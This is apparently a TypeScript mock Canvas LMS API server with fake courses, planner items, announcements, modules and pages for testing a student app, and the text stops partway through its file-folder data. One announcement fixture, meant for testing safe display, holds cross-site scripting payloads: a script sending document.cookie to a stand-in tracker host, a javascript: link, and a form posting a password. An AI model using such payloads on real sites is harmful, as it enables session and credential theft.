// A fake Canvas API with made-up courses, for testing without a real account.
// It mimics the quirks the app has to handle: pagination, rate limiting, hidden grades,
// courses you can't open yet, and items that should be filtered out. The courses'
// assignments, scores and grade totals are in mock-grades.json.

import { readFileSync } from 'node:fs'
import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http'
import type { AddressInfo } from 'node:net'
import { join } from 'node:path'
import mockGrades from './mock-grades.json'

export const MOCK_TOKEN = 'mock-token'

function at(now: Date, dayOffset: number, hour: number, minute = 0): string {
  const d = new Date(now)
  d.setHours(0, 0, 0, 0)
  // Calendar days, so an item stays on its day when the clocks change in between.
  d.setDate(d.getDate() + dayOffset)
  d.setHours(hour, minute, 0, 0)
  return d.toISOString()
}

const SYLLABUS_TEXT = `<h2>Course Syllabus</h2><p>${'Grading is based on exams, quizzes, labs and participation. '.repeat(8)}</p>`

/** A syllabus written out in Canvas's editor, with the things the app's HTML view has to handle. */
const RICH_SYLLABUS = [
  '<link rel="stylesheet" href="/mobile_theme.css"><script src="/mobile_theme.js"></script>',
  '<h2>BIO 201: Cell Biology</h2>',
  '<p><strong>Instructor:</strong> Prof. Elena Rivera &middot; <a href="mailto:rivera@school.example.edu">rivera@school.example.edu</a><br>',
  '<strong>Office hours:</strong> Tuesdays and Thursdays, 2&ndash;4pm, Science Hall 214</p>',
  '<h3>Grading</h3>',
  '<table border="1"><thead><tr><th>Category</th><th>Weight</th><th>Notes</th></tr></thead><tbody>',
  '<tr><td>Exams</td><td>45%</td><td>Two midterms and a cumulative final</td></tr>',
  '<tr><td>Quizzes</td><td>20%</td><td>Your lowest quiz score is dropped</td></tr>',
  '<tr><td>Labs</td><td>25%</td><td>Reports are due a week after each lab</td></tr>',
  '<tr><td>Participation</td><td>10%</td><td>&nbsp;</td></tr></tbody></table>',
  '<h3>Policies</h3>',
  '<ul><li>Late labs lose 10% a day, up to 3 days.</li><li>Missed exams need a note from the Dean of Students.</li>',
  '<li>Academic integrity: read the <a href="https://www.example.edu/integrity" target="_blank">university policy<span class="screenreader-only">Links to an external site.</span></a>.</li></ul>',
  '<p>Growth rates in lab 6 use <img class="equation_image" src="/equation_images/N(t)%3DN_0e%5E%7Brt%7D" alt="LaTeX: N(t)=N_0e^{rt}" data-equation-content="N(t)=N_0e^{rt}">.</p>',
  '<blockquote><p>Bring a lab notebook to every lab. No food or drink at the benches.</p></blockquote>'
].join('')

/** An announcement with a script, a tracking image and an off-site link, for checking it shows safely (#36). */
const UNSAFE_MESSAGE = [
  '<p onclick="steal()">Welcome to <strong>BIO 201</strong>! Start with the reading below.</p>',
  "<script>fetch('https://tracker.example/steal?c=' + document.cookie)</script><style>p { color: red }</style>",
  '<img src="https://tracker.example/pixel.gif?u=42" width="1" height="1" alt="">',
  '<p>Read <a href="https://www.example.org/cell-biology-primer" target="_blank">this primer<span class="screenreader-only">Links to an external site.</span></a>',
  ' and <a href="javascript:alert(document.cookie)">don&rsquo;t click this</a>.</p>',
  '<form action="https://tracker.example/form"><input name="password" value="secret"><button>Send</button></form>'
].join('')

/**
 * An announcement with pictures, videos, exponents and a wide table. `files` is the other site,
 * where Canvas keeps files: pictures there wait for a tap unless Canvas gave their address.
 */
const mediaMessage = (files: string) => `
<p>A cell is about 10<sup>&minus;5</sup> m across, and a mole is 6.02 &times; 10<sup>23</sup>. Water is H<sub>2</sub>O.</p>
<p><img src="/courses/101/files/9/preview" alt="Diagram of an animal cell" width="300"></p>
<p>Open the slides: <a href="https://slides.example.com/week-3"><img src="/courses/101/files/9/preview?in=link" alt="Week 3 slides" width="120"></a></p>
<p>From another site: <img src="${files}/offsite/campus.png" alt="Campus map"></p>
<p>A file that's gone: <img src="/courses/101/files/404/preview" alt="Old seating chart"></p>
<h3>Schedule</h3>
<table><tr><th>Week</th><th>Monday</th><th>Tuesday</th><th>Wednesday</th><th>Thursday</th><th>Friday</th><th>Assignment</th></tr>
<tr><td>1</td><td>Introduction</td><td>Microscopy lab</td><td>Prokaryotes</td><td>Discussion section</td><td>Membranes</td><td>Homework 1</td></tr>
<tr><td>2</td><td colspan="4">No class: fall break</td><td>Transport</td><td>Homework 2</td></tr></table>
<table><tr><th>Stage</th><th>Picture</th></tr><tr><td>Prophase</td><td><img src="/courses/101/files/9/preview?in=table" alt="Prophase"></td></tr></table>
<h3>Videos</h3>
<iframe src="/media_attachments_iframe/10?type=video" title="Lab safety" width="320" height="180"></iframe>
<iframe src="/media_objects_iframe/m-demo1?type=video" title="Recorded lecture"></iframe>
<iframe src="https://www.youtube.com/embed/jNQXAC9IVRw" title="At the zoo" width="560" height="315"></iframe>
<iframe src="https://player.vimeo.com/video/22439234" title="The Mountain"></iframe>
<audio controls src="/courses/101/files/11/download" title="Pronunciation guide"></audio>
<iframe src="https://video.example.com/embed/welcome" title="Welcome video"></iframe>
<img src="/tracker.gif?open=8007" width="1" height="1">`

/** A course's assignment groups, grade settings and totals, from mock-grades.json. */
function gradeData(id: number) {
  return mockGrades.courses.find((c) => c.id === id)
}

/** The grade settings and the totals Canvas shows the student, for a course's own fields. */
function gradeFields(id: number) {
  const course = gradeData(id)!
  return {
    apply_assignment_group_weights: course.apply_assignment_group_weights,
    grading_standard_id: course.grading_standard_id,
    enrollments: [{ type: 'student', ...course.enrollment }]
  }
}

type MockSubmission = { score: number | null; excused: boolean; workflow_state: string; grade?: string }
type MockAssignment = {
  id: number
  name: string
  points_possible: number
  submission_types: string[]
  omit_from_final_grade: boolean
  published: boolean
  grading_type?: string
  submission?: MockSubmission
}
type MockGroup = { id: number; name: string; assignments: MockAssignment[] } & Record<string, unknown>

/** A course's assignment groups from mock-grades.json. */
function groupsOf(id: number): MockGroup[] {
  return (gradeData(id)?.assignment_groups ?? []) as MockGroup[]
}

/** Due dates for work still to do that isn't in the planner or the Missing list: [days from today, hour, minute]. */
const DUE_LATER: Record<number, [number, number, number?]> = { 6103: [11, 13], 6203: [16, 9], 6304: [3, 17], 6402: [9, 10, 30] }
/** Handed in late, with this many points taken off. */
const LATE: Record<number, number> = { 6113: 2, 6217: 1 }
/** Graded 0 because nothing was handed in. */
const MISSED = new Set([6213])
/** Courses whose instructor hides the class statistics. */
const NO_STATISTICS = new Set([103])

const rating = (id: string, description: string, points: number) => ({ id, description, long_description: '', points })

type MockCriterion = {
  id: string
  description: string
  long_description?: string
  points: number
  ratings: ReturnType<typeof rating>[]
}

/** Rubrics, and the student's marks once the grade is posted. Row ids are the keys in the marks. */
const RUBRICS: Record<number, { title: string; criteria: MockCriterion[]; marks?: Record<string, unknown> }> = {
  9009: {
    title: 'Lab report rubric',
    criteria: [
      {
        id: '_h',
        description: 'Hypothesis',
        long_description: 'States a testable hypothesis about enzyme activity.',
        points: 10,
        ratings: [rating('h1', 'Clear and testable', 10), rating('h2', 'Vague', 5), rating('h3', 'Missing', 0)]
      },
      {
        id: '_d',
        description: 'Data and graphs',
        long_description: 'Labeled axes, units and a fitted curve.',
        points: 20,
        ratings: [rating('d1', 'Complete', 20), rating('d2', 'Some gaps', 12), rating('d3', 'Missing', 0)]
      },
      {
        id: '_c',
        description: 'Discussion',
        points: 10,
        ratings: [rating('c1', 'Insightful', 10), rating('c2', 'Adequate', 6), rating('c3', 'Missing', 0)]
      }
    ]
  },
  6301: {
    title: 'Argument essay rubric',
    criteria: [
      {
        id: '8226_6432',
        description: 'Thesis',
        long_description: 'A clear, arguable claim.',
        points: 40,
        ratings: [rating('t1', 'Excellent', 40), rating('t2', 'Good', 32), rating('t3', 'Developing', 20)]
      },
      {
        id: '8226_6433',
        description: 'Evidence',
        points: 40,
        ratings: [rating('e1', 'Excellent', 40), rating('e2', 'Good', 32), rating('e3', 'Developing', 20)]
      },
      {
        id: '8226_6434',
        description: 'Style and mechanics',
        points: 20,
        ratings: [rating('s1', 'Polished', 20), rating('s2', 'Some errors', 15), rating('s3', 'Many errors', 8)]
      }
    ],
    // 95 in all, the essay's score.
    marks: {
      '8226_6432': { points: 40, rating_id: 't1', comments: 'Sharp, arguable thesis.' },
      '8226_6433': { points: 37, rating_id: null, comments: 'Strong sources. One claim in section 3 needs a citation.' },
      '8226_6434': { points: 18, rating_id: null, comments: '' }
    }
  }
}

/** Comments on the student's submission. */
const COMMENTS: Record<number, { id: number; author_name: string; comment: string; daysAgo: number }[]> = {
  6301: [{ id: 1, author_name: 'Lin Chen', comment: 'Strong argument. Watch the transitions between sections 2 and 3.', daysAgo: 30 }],
  6122: [{ id: 2, author_name: 'Elena Rivera', comment: 'Good data. Label the axes on your second graph next time.', daysAgo: 40 }]
}

const DESCRIPTIONS: Record<number, string> = {
  9009:
    '<h3>Enzyme kinetics</h3><p>Write up your results from Lab 8. Your report should include:</p>' +
    '<ul><li>Your hypothesis</li><li>A graph of reaction rate against substrate concentration</li>' +
    '<li>A discussion of K<sub>m</sub> and V<sub>max</sub></li></ul>' +
    '<p>Upload one PDF. Use the <a href="/courses/101/files/12">report template</a>.</p>',
  6301:
    '<p>Write a 1,500-word argument about a local issue you care about. Use at least four sources.</p>' +
    '<p><strong>Bring a printed copy to class.</strong></p>'
}

const roundTo1 = (n: number) => Math.round(n * 10) / 10

/**
 * Turns a course's mock assignments into what Canvas sends: due dates relative to today
 * (matching the planner and the Missing list), the link, and how the submission went. A graded
 * submission without a score is a grade the instructor hasn't posted, so Canvas leaves out the
 * score and grade.
 */
function assignmentPresenter(courseId: number, data: Fixtures, now: Date, origin: string, includes: string[]) {
  const all = groupsOf(courseId).flatMap((g) => g.assignments)
  const handedIn = all
    .filter((a) => a.submission && a.submission.workflow_state !== 'unsubmitted')
    .map((a) => a.id)
    .sort((x, y) => x - y)
  const day = 86_400_000

  return (assignment: MockAssignment, groupId: number) => {
    const { submission, ...fields } = assignment
    const planned = data.planner.find((p) => p.course_id === courseId && p.plannable_id === assignment.id)
    const missing = data.missing.find((m) => m.course_id === courseId && m.id === assignment.id)
    const later = DUE_LATER[assignment.id]
    const index = handedIn.indexOf(assignment.id)
    const dueAt = assignment.submission_types.includes('not_graded')
      ? null
      : planned
        ? ((planned.plannable as { due_at?: string }).due_at ?? null)
        : missing
          ? missing.due_at
          : later
            ? at(now, later[0], later[1], later[2] ?? 0)
            : index >= 0
              ? at(now, -3 - 5 * (handedIn.length - 1 - index), 23, 59)
              : null
    const due = dueAt ? Date.parse(dueAt) : now.getTime() - day
    const lateBy = LATE[assignment.id]
    const hidden = submission?.workflow_state === 'graded' && submission.score === null && !submission.excused
    const posted = submission?.workflow_state === 'graded' && !hidden
    const turnedIn =
      !!submission && submission.workflow_state !== 'unsubmitted' && !submission.excused && !MISSED.has(assignment.id)
    const points = assignment.points_possible

    return {
      ...fields,
      assignment_group_id: groupId,
      due_at: dueAt,
      html_url: `${origin}/courses/${courseId}/assignments/${assignment.id}`,
      grading_type: assignment.grading_type ?? 'points',
      ...(includes.includes('submission') &&
        submission && {
          submission: {
            ...(hidden
              ? { excused: false, workflow_state: 'graded' }
              : { ...submission, grade: submission.grade ?? (submission.score === null ? null : String(submission.score)) }),
            submitted_at: turnedIn ? new Date(due + (lateBy ? day : -day)).toISOString() : null,
            posted_at: posted ? new Date(due + 2 * day).toISOString() : null,
            late: Boolean(lateBy),
            points_deducted: lateBy ?? null,
            missing: MISSED.has(assignment.id) || Boolean(missing),
            attempt: turnedIn ? 1 : null
          }
        }),
      ...(includes.includes('score_statistics') &&
        posted &&
        submission?.score != null &&
        !submission.excused &&
        points > 0 &&
        !NO_STATISTICS.has(courseId) && {
          score_statistics: {
            min: roundTo1(points * 0.42),
            max: points,
            mean: roundTo1(points * 0.78),
            ...(courseId === 101 && {
              lower_q: roundTo1(points * 0.68),
              median: roundTo1(points * 0.8),
              upper_q: roundTo1(points * 0.9)
            })
          }
        })
    }
  }
}

type Fixtures = ReturnType<typeof fixtures>

/** Courses starred in Canvas when the mock runs with `starred: true`. */
const STARRED = new Set([101, 102, 103, 104])

function fixtures(now: Date, files: string) {
  const fall = { name: 'Fall 2026', end_at: at(now, 20, 0) }
  const courses = [
    {
      id: 101,
      name: 'BIO 201: Cell Biology',
      course_code: 'BIO 201',
      syllabus_body: RICH_SYLLABUS,
      term: fall,
      ...gradeFields(101)
    },
    {
      id: 102,
      name: 'CHEM 110: General Chemistry',
      course_code: 'CHEM 110',
      syllabus_body: '<p>See the <a href="/courses/102/files/555/download">syllabus PDF</a>.</p>',
      term: fall,
      ...gradeFields(102)
    },
    {
      id: 103,
      name: 'ENGL 102: Writing & Argument',
      course_code: 'ENGL 102',
      syllabus_body: null,
      term: fall,
      ...gradeFields(103)
    },
    {
      id: 104,
      name: 'MATH 241: Calculus III',
      course_code: 'MATH 241',
      hide_final_grades: true,
      syllabus_body: SYLLABUS_TEXT,
      term: fall,
      ...gradeFields(104)
    },
    {
      id: 105,
      name: 'UNIV 100: First-Year Seminar',
      course_code: 'UNIV 100',
      syllabus_body: '<p>Pass/fail seminar.</p>',
      term: fall,
      ...gradeFields(105)
    },
    { id: 106, access_restricted_by_date: true },
    {
      // Last year's course that Canvas still lists as active.
      id: 107,
      name: 'PSYC 101: Intro to Psychology',
      course_code: 'PSYC 101',
      syllabus_body: null,
      term: { name: 'Spring 2025', end_at: at(now, -200, 0) },
      ...gradeFields(107)
    }
  ]

  const sub = (s: Record<string, boolean>) => ({
    submitted: false,
    graded: false,
    late: false,
    missing: false,
    excused: false,
    ...s
  })

  const planner = [
    {
      plannable_id: 9001,
      plannable_type: 'assignment',
      course_id: 103,
      html_url: '/courses/103/assignments/9001',
      plannable: { title: 'Reading Response 12', due_at: at(now, 0, 9), points_possible: 10 },
      submissions: sub({ submitted: true, graded: true })
    },
    {
      plannable_id: 9002,
      plannable_type: 'quiz',
      course_id: 101,
      html_url: '/courses/101/quizzes/9002',
      plannable: { title: 'Quiz 9: Membrane Transport', due_at: at(now, 0, 23, 59), points_possible: 20 },
      submissions: sub({})
    },
    {
      plannable_id: 9003,
      plannable_type: 'assignment',
      course_id: 102,
      html_url: '/courses/102/assignments/9003',
      plannable: { title: 'Problem Set 11', due_at: at(now, 1, 23, 59), points_possible: 25 },
      submissions: sub({ submitted: true })
    },
    {
      plannable_id: 9004,
      plannable_type: 'planner_note',
      course_id: null,
      context_name: undefined,
      plannable: { title: 'Email TA about the lab 6 regrade', todo_date: at(now, 1, 12) },
      submissions: false
    },
    {
      plannable_id: 9005,
      plannable_type: 'assignment',
      course_id: 104,
      html_url: '/courses/104/assignments/9005',
      plannable: { title: 'WebAssign 14.6', due_at: at(now, 2, 23, 59), points_possible: 12 },
      submissions: sub({})
    },
    {
      plannable_id: 9006,
      plannable_type: 'assessment_request',
      course_id: 103,
      html_url: '/courses/103/assignments/9010/submissions/77',
      plannable: { title: 'Peer review: Final Portfolio draft', todo_date: at(now, 2, 17) },
      submissions: false
    },
    {
      plannable_id: 9007,
      plannable_type: 'assignment',
      course_id: 103,
      html_url: '/courses/103/assignments/9007',
      plannable: { title: 'Final Portfolio', due_at: at(now, 3, 17), points_possible: 150 },
      submissions: sub({})
    },
    {
      plannable_id: 9008,
      plannable_type: 'discussion_topic',
      course_id: 102,
      html_url: '/courses/102/discussion_topics/9008',
      plannable: { title: 'Final exam review: post one question', due_at: at(now, 4, 23, 59), points_possible: 5 },
      submissions: sub({})
    },
    {
      plannable_id: 9009,
      plannable_type: 'assignment',
      course_id: 101,
      html_url: '/courses/101/assignments/9009',
      plannable: { title: 'Lab Report 8: Enzyme Kinetics', due_at: at(now, 5, 23, 59), points_possible: 40 },
      submissions: sub({})
    },
    {
      plannable_id: 9010,
      plannable_type: 'calendar_event',
      course_id: 105,
      html_url: '/calendar?event_id=9010',
      plannable: { title: 'Advising appointment', start_at: at(now, 6, 14) },
      submissions: false
    },
    {
      plannable_id: 9011,
      plannable_type: 'assignment',
      course_id: 104,
      html_url: '/courses/104/assignments/9011',
      plannable: { title: 'Final Exam', due_at: at(now, 9, 10, 30), points_possible: 200 },
      submissions: sub({})
    },
    {
      plannable_id: 9012,
      plannable_type: 'quiz',
      course_id: 101,
      html_url: '/courses/101/quizzes/9012',
      plannable: { title: 'Final Exam', due_at: at(now, 11, 13), points_possible: 150 },
      submissions: sub({})
    },
    // Should be filtered out: announcement, a course that isn't in the list, and an item past the window.
    {
      plannable_id: 9013,
      plannable_type: 'announcement',
      course_id: 101,
      plannable: { title: 'Announcement in the planner' }
    },
    {
      plannable_id: 9014,
      plannable_type: 'assignment',
      course_id: 999,
      plannable: { title: 'Old course assignment', due_at: at(now, 2, 12) },
      submissions: sub({})
    },
    {
      plannable_id: 9015,
      plannable_type: 'assignment',
      course_id: 102,
      plannable: { title: 'Way in the future', due_at: at(now, 30, 12) },
      submissions: sub({})
    }
  ].map((item) => ({ ...item, plannable_date: item.plannable.due_at ?? item.plannable.todo_date ?? item.plannable.start_at }))

  const missing = [
    // No due date (the instructor marked it missing by hand). Listed first so the sort has to move it.
    { id: 7005, name: 'Reading journal', course_id: 103, due_at: null, points_possible: 15, html_url: '' },
    { id: 7001, name: 'Lab 9 Pre-lab', course_id: 102, due_at: at(now, -3, 8), points_possible: 10, html_url: '' },
    { id: 7002, name: 'Quiz 7: Cell Signaling', course_id: 101, due_at: at(now, -10, 23, 59), points_possible: 20, html_url: '' },
    {
      id: 7003,
      name: 'WebAssign 14.3',
      course_id: 104,
      due_at: at(now, -6, 23, 59),
      points_possible: 12,
      html_url: '',
      planner_override: { marked_complete: true }
    },
    { id: 7004, name: 'Old course essay', course_id: 999, due_at: at(now, -40, 12), points_possible: 50, html_url: '' }
  ]

  const announcements = [
    {
      id: 8001,
      title: 'Final exam review session Thursday',
      context_code: 'course_101',
      posted_at: at(now, -1, 15, 20),
      user_name: 'Prof. Rivera',
      message:
        '<p>We&rsquo;ll meet in Room 214 from 6&ndash;8pm. Bring questions on chapters 9&ndash;12; I&#39;ll go through last year&apos;s exam.</p>'
    },
    {
      id: 8002,
      title: 'Lab 10 is cancelled',
      context_code: 'course_102',
      posted_at: at(now, -3, 9, 5),
      author: { display_name: 'Dr. Okafor' },
      message: '<p>Lab 10 will not meet this week. Your lab grade will be averaged over the remaining labs.</p>'
    },
    {
      id: 8003,
      title: 'Portfolio rubric posted',
      context_code: 'course_103',
      posted_at: at(now, -5, 11),
      user_name: 'Ms. Chen',
      message: '<p>The rubric for the Final Portfolio is now under Files &gt; Rubrics.</p>'
    },
    {
      id: 8004,
      title: 'Office hours moved',
      context_code: 'course_104',
      posted_at: at(now, -20, 10),
      user_name: 'Prof. Haddad',
      message: '<p>Too old to show.</p>'
    },
    // Older than the dashboard's two weeks, so they only show on the course's Announcements page.
    {
      id: 8005,
      title: 'Lab 6 plan and the week ahead',
      context_code: 'course_101',
      posted_at: at(now, -16, 8, 45),
      user_name: 'Prof. Rivera',
      message: [
        '<h3>This week</h3><ol><li>Read chapter 8 before Tuesday.</li><li>Lab 6 is on Thursday:<ul><li>Bring goggles</li><li>Print the worksheet</li></ul></li></ol>',
        '<p>Here&rsquo;s the setup for the bench:</p><p><img src="/courses/101/files/701/preview?verifier=mock" alt="Lab 6 bench setup"></p>',
        '<p>Watch this before lab:</p><iframe src="https://www.youtube.com/embed/jNQXAC9IVRw" title="Pipetting basics" width="560" height="315"></iframe>',
        '<p>Use this to log your readings:</p><pre>time (min)  absorbance\n0           0.00\n5           0.12</pre>'
      ].join(''),
      attachments: [{ id: 702, display_name: 'Lab 6 worksheet.pdf', url: '/files/702/download?verifier=mock', size: 184320 }]
    },
    {
      id: 8007,
      title: 'Week 3 pictures and videos',
      context_code: 'course_101',
      posted_at: at(now, -18, 9),
      user_name: 'Prof. Rivera',
      message: mediaMessage(files)
    },
    {
      id: 8006,
      title: 'Welcome to BIO 201',
      context_code: 'course_101',
      posted_at: at(now, -30, 9),
      user_name: 'Prof. Rivera',
      message: UNSAFE_MESSAGE
    }
  ]

  // Each course's navigation, and who teaches it. Instructors hide tabs, rename them and add links.
  const tab = (courseId: number, id: string, label: string, position: number, more: Record<string, unknown> = {}) => ({
    id,
    label,
    html_url: id === 'home' ? `/courses/${courseId}` : `/courses/${courseId}/${id}`,
    position,
    visibility: 'public',
    type: 'internal',
    ...more
  })
  const tabs: Record<number, unknown[]> = {
    101: [
      tab(101, 'home', 'Home', 1),
      tab(101, 'announcements', 'Announcements', 2),
      tab(101, 'syllabus', 'Syllabus', 3),
      tab(101, 'modules', 'Weekly Plan', 4),
      tab(101, 'assignments', 'Assignments', 5),
      tab(101, 'quizzes', 'Quizzes', 6),
      tab(101, 'grades', 'Grades', 7),
      tab(101, 'people', 'People', 8),
      tab(101, 'files', 'Files', 9, { hidden: true }),
      tab(101, 'context_external_tool_4', 'Lecture Recordings', 10, {
        type: 'external',
        html_url: '/courses/101/external_tools/4'
      })
    ],
    102: [
      tab(102, 'home', 'Home', 1),
      tab(102, 'assignments', 'Assignments', 2),
      tab(102, 'discussions', 'Discussions', 3, { html_url: '/courses/102/discussion_topics' }),
      tab(102, 'grades', 'Grades', 4),
      tab(102, 'pages', 'Pages', 5, { html_url: '/courses/102/wiki' }),
      tab(102, 'files', 'Files', 6)
    ],
    103: [tab(103, 'home', 'Home', 1), tab(103, 'assignments', 'Assignments', 2), tab(103, 'grades', 'Grades', 3)],
    104: [tab(104, 'home', 'Home', 1), tab(104, 'syllabus', 'Syllabus', 2), tab(104, 'assignments', 'Assignments', 3)],
    107: [tab(107, 'home', 'Home', 1), tab(107, 'grades', 'Grades', 2)]
    // Not 105: Canvas answers 404 for its tabs.
  }

  const person = (id: number, name: string, type: string) => ({ id, name, enrollments: [{ type }] })
  const teachers: Record<number, unknown[]> = {
    101: [
      person(23, 'Priya Nair', 'TaEnrollment'),
      person(21, 'Elena Rivera', 'TeacherEnrollment'),
      person(22, 'Marcus Bell', 'TaEnrollment')
    ],
    102: [person(24, 'Chidi Okafor', 'TeacherEnrollment')],
    103: [person(25, 'Lin Chen', 'TeacherEnrollment')],
    105: [person(26, 'Dana Whitfield', 'TeacherEnrollment')],
    107: [person(27, 'Robin Castellanos', 'TeacherEnrollment')]
    // Not 104: Canvas won't let students see who's in it.
  }

  const colors = {
    custom_colors: { course_101: '#2E7D32', course_102: '#C2410C', course_103: '#7E3FBF', course_104: '#1D5FC4' }
  }

  return { courses, planner, missing, announcements, tabs, teachers, colors }
}

// Modules, pages and files. Course 101 has modules (its Pages and Files sections are off, but
// pages in its modules still open); 102 has pages and files.
function courseContent(now: Date) {
  const item = (
    id: number,
    position: number,
    type: string,
    title: string,
    more: Record<string, unknown> = {}
  ): Record<string, unknown> => ({
    id,
    position,
    type,
    title,
    indent: 0,
    ...(type !== 'SubHeader' && { html_url: `/courses/101/modules/items/${id}` }),
    ...more
  })
  const done = (type: string, completed = true) => ({ completion_requirement: { type, completed } })
  const waitingOn = (moduleId: number, name: string) => ({
    content_details: { locked_for_user: true, lock_info: { asset_string: 'x', context_module: { id: moduleId, name } } }
  })
  const modules: Record<number, Record<string, unknown>[]> = {
    101: [
      {
        id: 501,
        name: 'Week 1: Cells and membranes',
        position: 1,
        state: 'completed',
        requirement_type: 'all',
        require_sequential_progress: false,
        prerequisite_module_ids: [],
        items: [
          item(1101, 1, 'SubHeader', 'Before class'),
          item(1102, 2, 'Page', 'Lab safety', { page_url: 'lab-safety', ...done('must_view') }),
          item(1103, 3, 'File', 'Week 1 slides.pdf', { content_id: 701, ...done('must_view') }),
          item(1104, 4, 'ExternalUrl', 'Cell structure explorer', {
            external_url: 'https://example.org/cells',
            new_tab: true,
            ...done('must_view')
          }),
          item(1105, 5, 'SubHeader', 'After class'),
          item(1106, 6, 'Assignment', 'Lab 4: Microscopy', {
            content_id: 6124,
            ...done('must_submit'),
            content_details: { points_possible: 30, locked_for_user: false }
          })
        ]
      },
      {
        id: 502,
        name: 'Week 2: Enzymes',
        position: 2,
        state: 'started',
        requirement_type: 'all',
        require_sequential_progress: true,
        prerequisite_module_ids: [501],
        items: [
          item(1201, 1, 'Page', 'Enzyme kinetics notes', { page_url: 'enzyme-notes', ...done('must_view') }),
          item(1202, 2, 'Assignment', 'Lab Report 8: Enzyme Kinetics', {
            content_id: 9009,
            ...done('must_submit', false),
            content_details: { due_at: at(now, 5, 23, 59), points_possible: 40, locked_for_user: false }
          }),
          item(1203, 3, 'Discussion', 'Enzymes around you', {
            content_id: 8101,
            indent: 1,
            ...done('must_contribute', false),
            ...waitingOn(502, 'Week 2: Enzymes')
          }),
          item(1204, 4, 'Quiz', 'Quiz 8: Enzymes', {
            content_id: 6118,
            completion_requirement: { type: 'min_score', min_score: 16, completed: false },
            ...waitingOn(502, 'Week 2: Enzymes')
          })
        ]
      },
      {
        id: 503,
        name: 'Week 3: Cell respiration',
        position: 3,
        state: 'locked',
        unlock_at: at(now, 5, 8),
        requirement_type: 'all',
        prerequisite_module_ids: [502],
        items: [
          item(1301, 1, 'Page', 'Respiration reading', { page_url: 'respiration-reading', ...done('must_view', false) }),
          item(1302, 2, 'File', 'Lab 9 handout.pdf', { content_id: 702 }),
          item(1303, 3, 'ExternalTool', 'Lab simulation', { content_id: 4 })
        ]
      },
      {
        id: 504,
        name: 'Final review',
        position: 4,
        state: 'locked',
        requirement_type: 'one',
        prerequisite_module_ids: [503],
        items: [
          item(1401, 1, 'Page', 'Final review guide', { page_url: 'final-review-guide', ...done('must_view', false) }),
          item(1402, 2, 'Assignment', 'Lab safety training', { content_id: 6125, ...done('must_mark_done', false) })
        ]
      },
      // Its items come from their own request, as for a module with more than 100.
      { id: 505, name: 'Extra reading', position: 5, state: 'unlocked', requirement_type: 'all', items_count: 3 }
    ]
  }
  const moduleItems: Record<number, Record<string, unknown>[]> = {
    505: [
      item(1501, 1, 'Page', 'Further reading', { page_url: 'further-reading' }),
      item(1502, 2, 'File', 'Chapter 9 (posted later).pdf', {
        content_id: 703,
        indent: 1,
        content_details: { locked_for_user: true, lock_info: { asset_string: 'attachment_703', unlock_at: at(now, 3, 9) } }
      }),
      item(1503, 3, 'File', 'Quiz 7 answer key.pdf', {
        content_id: 704,
        indent: 1,
        content_details: {
          locked_for_user: true,
          lock_info: { asset_string: 'attachment_704', lock_at: at(now, -2, 23, 59), can_view: true }
        }
      })
    ]
  }

  const page = (courseId: number, url: string, title: string, updatedDays: number, body: string | null, more = {}) => ({
    url,
    title,
    page_id: url.length,
    created_at: at(now, updatedDays - 30, 9),
    updated_at: at(now, updatedDays, 9),
    front_page: false,
    published: true,
    locked_for_user: false,
    html_url: `/courses/${courseId}/pages/${url}`,
    body,
    ...more
  })
  const pages: Record<number, ReturnType<typeof page>[]> = {
    101: [
      page(101, 'lab-safety', 'Lab safety', -40,
        '<h2>Before every lab</h2><ol><li>Tie back long hair.</li><li>Wear goggles and closed shoes.</li><li>Know where the eyewash station is.</li></ol><p>Questions? Ask a TA or read the <a href="https://example.org/lab-safety">safety handbook</a>.</p>'),
      page(101, 'enzyme-notes', 'Enzyme kinetics notes', -9,
        '<h2>Michaelis–Menten</h2><p>The rate is <img class="equation_image" alt="LaTeX: v = \\frac{V_{max}[S]}{K_m + [S]}" data-equation-content="v = \\frac{V_{max}[S]}{K_m + [S]}">.</p><table><tr><th>Term</th><th>Meaning</th></tr><tr><td>V<sub>max</sub></td><td>The fastest rate</td></tr><tr><td>K<sub>m</sub></td><td>The substrate level at half that rate</td></tr></table>'),
      page(101, 'respiration-reading', 'Respiration reading', -1, null, {
        locked_for_user: true,
        lock_info: { asset_string: 'wiki_page_3', context_module: { id: 503, name: 'Week 3: Cell respiration' } }
      }),
      page(101, 'final-review-guide', 'Final review guide', -1, null, {
        locked_for_user: true,
        lock_info: { asset_string: 'wiki_page_4', context_module: { id: 504, name: 'Final review' } }
      }),
      page(101, 'further-reading', 'Further reading', -20,
        '<p>For the curious:</p><ul><li><a href="https://example.org/mitochondria">Mitochondria, in depth</a></li><li><a href="/courses/101/files/705">Review article (PDF)</a></li></ul>')
    ],
    102: [
      page(102, 'start-here', 'Start here', -50,
        '<h2>Welcome to General Chemistry</h2><p>Start with the <a href="/courses/102/assignments/syllabus">syllabus</a>, then read <a href="/courses/102/pages/lab-safety-rules">Lab safety rules</a>.</p>',
        { front_page: true }),
      page(102, 'lab-safety-rules', 'Lab safety rules', -45, '<ul><li>Goggles on at all times.</li><li>No food or drink.</li></ul>'),
      page(102, 'office-hours', 'Office hours', -3, '<p><strong>Dr. Okafor:</strong> Mondays 1–3pm, Chem 210.</p>'),
      page(102, 'exam-1-study-guide', 'Exam 1 study guide', -1, null, {
        locked_for_user: true,
        lock_info: { asset_string: 'wiki_page_9', unlock_at: at(now, 2, 8) }
      }),
      page(102, 'week-2-notes', 'Week 2 notes', -30, '<p>Stoichiometry.</p>'),
      page(102, 'week-10-notes', 'Week 10 notes', -2, '<p>Equilibrium.</p>')
    ]
  }

  const folder = (id: number, name: string, parent: number | null, more = {}) => ({
    id,
    name,
    full_name: name,
    parent_folder_id: parent,
    updated_at: at(now, -10, 9),
    locked_for_user: false,
    hidden_for_user: false,
    ...more
  })
  const file = (id: number, folderId: number, name: string, size: number, mime: string, updatedDays: number, more = {}) => ({
    id,
    folder_id: folderId,
    display_name: name,
    filename: name.replaceAll(' ', '+'),
    size,
    mime_class: mime,
    modified_at: at(now, updatedDays, 10),
    updated_at: at(now, updatedDays, 10),
    url: `/files/${id}/download?download_frd=1&verifier=mock`,
    locked_for_user: false,
    hidden_for_user: false,
    ...more
  })
  const folders: Record<number, ReturnType<typeof folder>[]> = {
    101: [folder(400, 'course files', null)],
    102: [
      folder(300, 'course files', null),
      folder(301, 'Lectures', 300),
      folder(302, 'Week 1', 301),
      folder(303, 'Week 10', 301),
      folder(304, 'Labs', 300),
      folder(305, 'Answer keys', 300, { hidden: true, hidden_for_user: true }),
      folder(306, 'Exams', 300, { locked_for_user: true, unlock_at: at(now, 6, 8) })
    ],
